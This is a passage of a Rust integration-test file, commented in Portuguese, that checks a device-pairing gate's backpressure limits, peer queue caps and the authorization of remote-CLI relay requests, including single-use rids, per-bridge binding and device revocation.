    let limits = Limits {
        enter_every: Duration::from_secs(2),
        ..Limits::default()
    };
    let r = rig_with(d.dial(), limits);
    let entered: Arc<Mutex<Vec<(PublicKey, Uuid)>>> = Arc::default();
    let seen = entered.clone();
    r.gate
        .on_enter(Some(Arc::new(move |k, id| lock(&seen).push((k, id)))));
    let (mut p, h) = dial(&r);
    p.hello();
    p.send(Request::List { seq: 1 });
    assert!(matches!(p.recv(), Some(Reply::Ptys { .. })));
    let cycle = |p: &mut Peer| {
        let seq = p.seq();
        p.send(Request::Attach {
            seq,
            id: GRID,
            relay: false,
        });
        assert!(matches!(p.recv(), Some(Reply::Attached { .. })));
        let seq = p.seq();
        p.send(Request::Detach {
            seq,
            id: GRID,
            processed: None,
        });
        assert_eq!(p.recv(), Some(Reply::Ok { seq }));
    };
    let t = Instant::now();
    for _ in 0..30 {
        cycle(&mut p);
    }
    // Sem prazo de relógio na asserção (o runner do macOS do CI já levou
    // mais que 400 ms nas 30 voltas): a conta só vale se as voltas couberam
    // no intervalo, e o intervalo é folgado.
    let took = t.elapsed();
    let notices = lock(&entered).len();
    if took < Duration::from_secs(2) {
        assert_eq!(notices, 1);
    }
    std::thread::sleep(Duration::from_millis(2_100));
    let before = lock(&entered).len();
    cycle(&mut p);
    assert_eq!(
        lock(&entered).len(),
        before + 1,
        "passado o intervalo, avisa de novo"
    );
    p.sock.shutdown(Shutdown::Both).unwrap();
    join(h);
}

/// Um daemon que, no `Attach`, manda saída sem parar até a conexão cair, e
/// diz quantos bytes conseguiu mandar.
fn flooding_daemon() -> (
    tempfile::TempDir,
    DaemonDial,
    std::sync::mpsc::Receiver<usize>,
) {
    let dir = tmp();
    let path = dir.path().join("f.sock");
    let listener = UnixListener::bind(&path).unwrap();
    let (tx, rx) = std::sync::mpsc::channel();
    std::thread::spawn(move || {
        for conn in listener.incoming() {
            let Ok(conn) = conn else { return };
            let tx = tx.clone();
            std::thread::spawn(move || {
                let mut out = conn.try_clone().unwrap();
                let mut input = BufReader::new(conn);
                while let Ok(Some(f)) = read_frame::<Request>(&mut input) {
                    let reply = match f.header {
                        Request::Hello { v } => Reply::HelloOk { v, pid: 1 },
                        Request::List { seq } => Reply::Ptys {
                            seq,
                            ptys: listed(),
                        },
                        Request::Attach { seq, id, .. } => {
                            let attached = Reply::Attached {
                                seq,
                                id,
                                exited: None,
                                seen: 0,
                                lost: 0,
                                start: None,
                            };
                            if write_frame(&mut out, &Frame::new(attached)).is_err() {
                                return;
                            }
                            let chunk = vec![b'x'; 16 << 10];
                            let mut sent = 0usize;
                            while write_frame(
                                &mut out,
                                &Frame::with_body(Reply::Output { id }, chunk.clone()),
                            )
                            .is_ok()
                            {
                                sent += chunk.len();
                            }
                            let _ = tx.send(sent);
                            return;
                        }
                        _ => continue,
                    };
                    if write_frame(&mut out, &Frame::new(reply)).is_err() {
                        return;
                    }
                }
            });
        }
    });
    let dial: DaemonDial = Arc::new(move || UnixStream::connect(&path));
    (dir, dial, rx)
}

/// T8 (adiado da S6b): um par que não lê (link lento) não segura a leitura
/// do daemon, e com ela o PTY daqui: a fila dele passa do teto e a ponte
/// cai. O daemon nunca fica parado esperando o par.
#[test]
fn a_slow_peer_is_cut_instead_of_holding_the_daemon() {
    let (_dir, daemon, sent) = flooding_daemon();
    let limits = Limits {
        peer_backlog: 256 << 10,
        ..Limits::default()
    };
    let r = rig_with(daemon, limits);
    let (mut p, h) = dial(&r);
    p.hello();
    p.send(Request::List { seq: 1 });
    assert!(matches!(p.recv(), Some(Reply::Ptys { .. })));
    p.send(Request::Attach {
        seq: 2,
        id: GRID,
        relay: false,
    });
    // O par para de ler: a ponte cai sozinha, e a conexão com o daemon
    // fecha (o falso para de mandar e diz quanto foi).
    assert_eq!(join(h), End::Dropped);
    let bytes = sent
        .recv_timeout(WAIT)
        .expect("o daemon ficou preso no par");
    // `>=`: a fila conta o cabeçalho de cada quadro, então o 16.º bloco de
    // 16 KiB já passa do teto, e o 17.º `write` do falso pode perder a
    // corrida com o fechamento.
    assert!(bytes >= 256 << 10, "{bytes}");
    assert!(r.gate.presence().is_empty());
    drop(p);
}

/// Gate do T8b, S1: a fila do par conta o quadro inteiro (o `Ptys` tem
/// corpo vazio e cabeçalho grande) e tem teto de quadros; passou de um ou
/// de outro, o par é dado por perdido e os ids voltam.
#[test]
fn the_peer_queue_counts_headers_and_caps_frames() {
    let ptys = |n: usize| {
        Frame::new(Reply::Ptys {
            seq: 1,
            ptys: (0..n)
                .map(|i| PtyInfo {
                    id: Uuid::from_u128(i as u128),
                    pid: None,
                    cols: 80,
                    rows: 24,
                    exited: None,
                    meta: None,
                    sweep: Sweep::Never,
                    attached: false,
                    label: Some("x".repeat(200)),
                })
                .collect(),
        })
    };
    let one = queued_size(&ptys(16));
    assert!(one > 16 * 200, "{one}");
    // Cabem 4 desses; o 5º derruba.
    let q = PeerQueue::new(4 * one, 1024);
    for _ in 0..4 {
        assert!(q.push(ptys(16), vec![]).is_ok());
    }
    let born = Uuid::from_u128(0xb0);
    assert_eq!(q.push(ptys(16), vec![born]), Err(vec![born]));
    assert!(q.is_gone());

    // Teto de quadros: quadros minúsculos também enchem.
    let q = PeerQueue::new(usize::MAX, 8);
    for _ in 0..8 {
        assert!(q.push(Frame::new(Reply::Ok { seq: 1 }), vec![]).is_ok());
    }
    assert!(q.push(Frame::new(Reply::Ok { seq: 1 }), vec![]).is_err());
}

// --- CLI remota (fatia 7) -----------------------------------------------------

fn relay_reply(seq: u64, rid: &str) -> Request {
    Request::RelayReply {
        seq,
        rid: rid.into(),
        code: 0,
        stderr: String::new(),
    }
}

fn relay_replies(d: &FakeDaemon) -> Vec<String> {
    d.seen()
        .into_iter()
        .filter_map(|r| match r {
            Request::RelayReply { rid, .. } => Some(rid),
            _ => None,
        })
        .collect()
}

/// O `relay` de cada `Attach` da sessão `id` que chegou ao daemon, na ordem.
fn attach_relays(d: &FakeDaemon, id: Uuid) -> Vec<bool> {
    d.seen()
        .into_iter()
        .filter_map(|r| match r {
            Request::Attach { id: got, relay, .. } if got == id => Some(relay),
            _ => None,
        })
        .collect()
}

fn refused_rid(reply: Option<Reply>, seq: u64) -> bool {
    matches!(reply, Some(Reply::Error { seq: s, message })
        if s == seq && message == filter::RELAY_UNKNOWN)
}

/// O par pede `Attach` da sessão `id` com `relay`.
fn attach_relay(p: &mut Peer, id: Uuid) {
    let seq = p.seq();
    p.send(Request::Attach {
        seq,
        id,
        relay: true,
    });
    assert!(matches!(p.recv(), Some(Reply::Attached { .. })));
}

/// O par abre uma sessão pelo portão (é o dono dela) e se liga com `relay`.
fn open_with_relay(p: &mut Peer) -> Uuid {
    p.hello();
    let id = Uuid::new_v4();
    assert!(matches!(p.new_session(id), Some(Reply::Spawned { .. })));
    attach_relay(p, id);
    id
}

/// O `rid` do `RelayAsk` da sessão `session` que chegou ao par.
fn ask_rid(reply: Option<Reply>, session: Uuid) -> String {
    match reply {
        Some(Reply::RelayAsk { id, rid, argv }) if id == session => {
            assert_eq!(argv, ["pane", "ls"]);
            rid
        }
        other => panic!("{other:?}"),
    }
}

/// Nada mais na fila do par: o próximo quadro já é a resposta deste `List`.
fn nothing_queued(p: &mut Peer) {
    let seq = p.seq();
    p.send(Request::List { seq });
    match p.recv() {
        Some(Reply::Ptys { seq: got, .. }) => assert_eq!(got, seq),
        other => panic!("{other:?}"),
    }
}

/// Um segundo aparelho pareado, de outro nó, já com o `Hello` e a grade.
fn second_device(r: &Rig) -> (Peer, JoinHandle<End>) {
    const OTHER_NODE: &str = "nOTHER";
    let key = DeviceKey::generate().unwrap();
    let other = whois(OTHER_NODE, OWNER);
    let verified = check_peer(&me(), &other).unwrap();
    r.pairings.pair(&key.public(), &verified).unwrap();
    let (p, h) = dial_from(r, &key, other, OTHER_NODE).unwrap();
    let mut p = p.expect("handshake");
    p.hello();
    nothing_queued(&mut p);
    (p, h)
}

/// A sessão que o portão abre nasce ligada à CLI remota: o spawn vai com
/// `relay` (o par não decide isso), a pasta do agente tem o shim `tyba`, e
/// o `Attach` de quem a abriu leva ao daemon o `relay` que ele pediu.
#[test]
fn a_session_opened_through_the_gate_is_linked_to_the_remote_cli() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let (mut p, h) = dial(&r);
    p.hello();
    let id = Uuid::new_v4();
    // O `spawn` do teste vai com `relay: false`: quem manda é o portão.
    assert!(matches!(p.new_session(id), Some(Reply::Spawned { .. })));
    let relay = d.seen().into_iter().find_map(|r| match r {
        Request::Spawn { id: got, relay, .. } if got == id => Some(relay),
        _ => None,
    });
    assert_eq!(relay, Some(true));
    let env = spawned_env(&d, id);
    assert!(
        !env.iter().any(|(k, _)| k == "TYBA_RELAY_TOKEN"),
        "o token é do daemon, nunca do env montado aqui"
    );
    assert!(fake_agent(r._base.path())
        .wrapper_dir
        .join("tyba")
        .is_file());
    attach_relay(&mut p, id);
    // Os dois pedidos que o daemon falso manda a quem responde.
    ask_rid(p.recv(), id);
    ask_rid(p.recv(), id);
    p.send(Request::Attach {
        seq: 50,
        id,
        relay: false,
    });
    assert!(matches!(p.recv(), Some(Reply::Attached { .. })));
    assert_eq!(attach_relays(&d, id), [true, false]);
    drop(p);
    assert_eq!(join(h), End::Dropped);
}

/// Revisão do #744 (segurança): o `Known` é do portão inteiro, então outro
/// aparelho pareado enxerga a sessão que o primeiro abriu. Ele pode se
/// ligar a ela, mas o `relay` dele não chega ao daemon: não vira o último
/// assinante com relay e não recebe (nem responde) os pedidos do `tyba` de
/// lá. Quem abriu continua recebendo. Sessão da grade (não nasceu pelo
/// portão) não tem dono: ninguém se liga a ela com relay.
#[test]
fn only_the_device_that_opened_a_session_answers_its_remote_cli() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let (mut a, ha) = dial(&r);
    let id = open_with_relay(&mut a);
    let first = [ask_rid(a.recv(), id), ask_rid(a.recv(), id)];
    assert_eq!(first, [RID_1, RID_2]);
    for (rid, seq) in first.iter().zip([20, 21]) {
        a.send(relay_reply(seq, rid));
        assert_eq!(a.recv(), Some(Reply::Ok { seq }));
    }

    // O segundo aparelho, na MESMA sessão, pedindo relay.
    let (mut c, hc) = second_device(&r);
    attach_relay(&mut c, id);
    assert_eq!(
        attach_relays(&d, id),
        [true, false],
        "o relay do segundo aparelho não chega ao daemon"
    );
    nothing_queued(&mut c);
    assert_eq!(r.gate.relays.open(), 0, "nenhum rid saiu para ele");
    // Ele também não responde por um rid da sessão.
    c.send(relay_reply(30, RID_1));
    assert!(refused_rid(c.recv(), 30));

    // Quem abriu segue recebendo (o daemon falso manda a cada attach com
    // relay que chega a ele).
    attach_relay(&mut a, id);
    assert_eq!(ask_rid(a.recv(), id), RID_1);
    assert_eq!(ask_rid(a.recv(), id), RID_2);
    assert_eq!(attach_relays(&d, id), [true, false, true]);

    // Sessão da grade: nem quem abre sessões pelo portão se liga com relay.
    nothing_queued(&mut a);
    attach_relay(&mut a, GRID);
    assert_eq!(attach_relays(&d, GRID), [false]);
    nothing_queued(&mut a);
    for (p, h) in [(a, ha), (c, hc)] {
        p.sock.shutdown(Shutdown::Both).unwrap();
        assert_eq!(join(h), End::Dropped);
    }
}

/// O `RelayAsk` de uma sessão que o par pode tocar chega a ele; o de uma
/// sessão de fora (do Orbit), nunca. Só a resposta com o `rid` repassado
/// vai ao daemon, uma vez: `rid` desconhecido e `rid` repetido são
/// recusados aqui. O fim da ponte esquece os que sobraram.
#[test]
fn a_relay_ask_reaches_the_peer_and_only_its_single_answer_reaches_the_daemon() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let (mut p, h) = dial(&r);
    let id = open_with_relay(&mut p);
    // O do ORBIT não saiu: o primeiro que chega já é o da sessão dele.
    assert_eq!(ask_rid(p.recv(), id), RID_1);
    assert_eq!(ask_rid(p.recv(), id), RID_2);
    assert_eq!(r.gate.relays.open(), 2);

    // `rid` que o portão nunca repassou (o do ORBIT, e um inventado).
    for (seq, rid) in [(30, RID_ORBIT), (31, "000000000000000000000000000000ee")] {
        p.send(relay_reply(seq, rid));
        assert!(refused_rid(p.recv(), seq), "{rid}");
    }
    assert!(relay_replies(&d).is_empty());

    // A resposta de verdade, com o stdout no corpo.
    p.send_body(relay_reply(32, RID_1), b"saida".to_vec());
    assert_eq!(p.recv(), Some(Reply::Ok { seq: 32 }));
    assert_eq!(relay_replies(&d), [RID_1]);

    // Repetida: uso único.
    p.send(relay_reply(33, RID_1));
    assert!(refused_rid(p.recv(), 33));
    assert_eq!(relay_replies(&d), [RID_1]);
    // O `seq` recusado não ficou em voo.
    p.send(Request::List { seq: 33 });
    assert!(matches!(p.recv(), Some(Reply::Ptys { seq: 33, .. })));

    assert_eq!(r.gate.relays.open(), 1, "o RID_2 segue em aberto");
    p.sock.shutdown(Shutdown::Both).unwrap();
    assert_eq!(join(h), End::Dropped);
    assert_eq!(r.gate.relays.open(), 0, "a ponte acabou");
}

/// O `rid` só responde pela PONTE que recebeu o `RelayAsk`. Aqui a recusa
/// é pela ponte nos dois casos: a de outro aparelho pareado e uma segunda
/// ponte do mesmo aparelho. A recusa só por aparelho (mesma ponte, outra
/// chave) não acontece numa ponte de verdade e fica no teste de unidade
/// (`limit::a_rid_only_answers_for_the_device_and_bridge_it_went_to`).
#[test]
fn a_relay_answer_on_another_bridge_never_reaches_the_daemon() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let (mut a, ha) = dial(&r);
    let id = open_with_relay(&mut a);
    assert_eq!(ask_rid(a.recv(), id), RID_1);
    assert_eq!(ask_rid(a.recv(), id), RID_2);

    let (mut b, hb) = second_device(&r);
    b.send(relay_reply(40, RID_1));
    assert!(refused_rid(b.recv(), 40), "ponte de outro aparelho");

    let (mut a2, ha2) = dial(&r);
    a2.hello();
    a2.send(relay_reply(1, RID_1));
    assert!(refused_rid(a2.recv(), 1), "outra ponte do mesmo aparelho");
    assert!(relay_replies(&d).is_empty());

    // A tentativa alheia não gastou o rid: quem recebeu ainda responde.
    a.send(relay_reply(41, RID_1));
    assert_eq!(a.recv(), Some(Reply::Ok { seq: 41 }));
    assert_eq!(relay_replies(&d), [RID_1]);
    for (p, h) in [(a, ha), (b, hb), (a2, ha2)] {
        p.sock.shutdown(Shutdown::Both).unwrap();
        assert_eq!(join(h), End::Dropped);
    }
}

/// Limite por aparelho: com o teto de pedidos em aberto cheio, o `RelayAsk`
/// seguinte não sai para o par (recusa sem fila), e o `rid` dele nunca
/// responde.
#[test]
fn relay_asks_above_the_device_cap_are_not_forwarded() {
    let d = FakeDaemon::start();
    let limits = Limits {
        max_relays_per_device: 1,
        ..Limits::default()
    };
    let r = rig_with(d.dial(), limits);
    let (mut p, h) = dial(&r);
    let id = open_with_relay(&mut p);
    assert_eq!(ask_rid(p.recv(), id), RID_1);
    // O segundo não veio.
    nothing_queued(&mut p);
    assert_eq!(r.gate.relays.open(), 1);
    p.send(relay_reply(40, RID_2));
    assert!(refused_rid(p.recv(), 40), "nunca foi repassado");
    p.send(relay_reply(41, RID_1));
    assert_eq!(p.recv(), Some(Reply::Ok { seq: 41 }));
    assert_eq!(relay_replies(&d), [RID_1]);
    p.sock.shutdown(Shutdown::Both).unwrap();
    assert_eq!(join(h), End::Dropped);
}

/// Revogar o aparelho derruba a ponte e o portão esquece os `rid` que ele
/// tinha em aberto; uma ponte nova dele nem passa do handshake, então não
/// há por onde responder.
#[test]
fn revoking_a_device_forgets_its_open_relay_asks_and_refuses_a_new_bridge() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let (mut p, h) = dial(&r);
    let id = open_with_relay(&mut p);
    assert_eq!(ask_rid(p.recv(), id), RID_1);
    assert_eq!(ask_rid(p.recv(), id), RID_2);
    assert_eq!(r.gate.relays.open(), 2);
    assert_eq!(r.gate.revoke(&r.peer_key.public()), Ok(true));
    assert_eq!(join(h), End::Revoked);
    assert_eq!(r.gate.relays.open(), 0);
    let (again, h2) = dial_as(&r, &r.peer_key, whois(PEER_NODE, OWNER)).unwrap();
    assert!(again.is_none(), "o handshake do revogado falha");
    assert_eq!(join(h2), End::Handshake(noise::Error::Unauthorized));
    assert!(relay_replies(&d).is_empty());
}
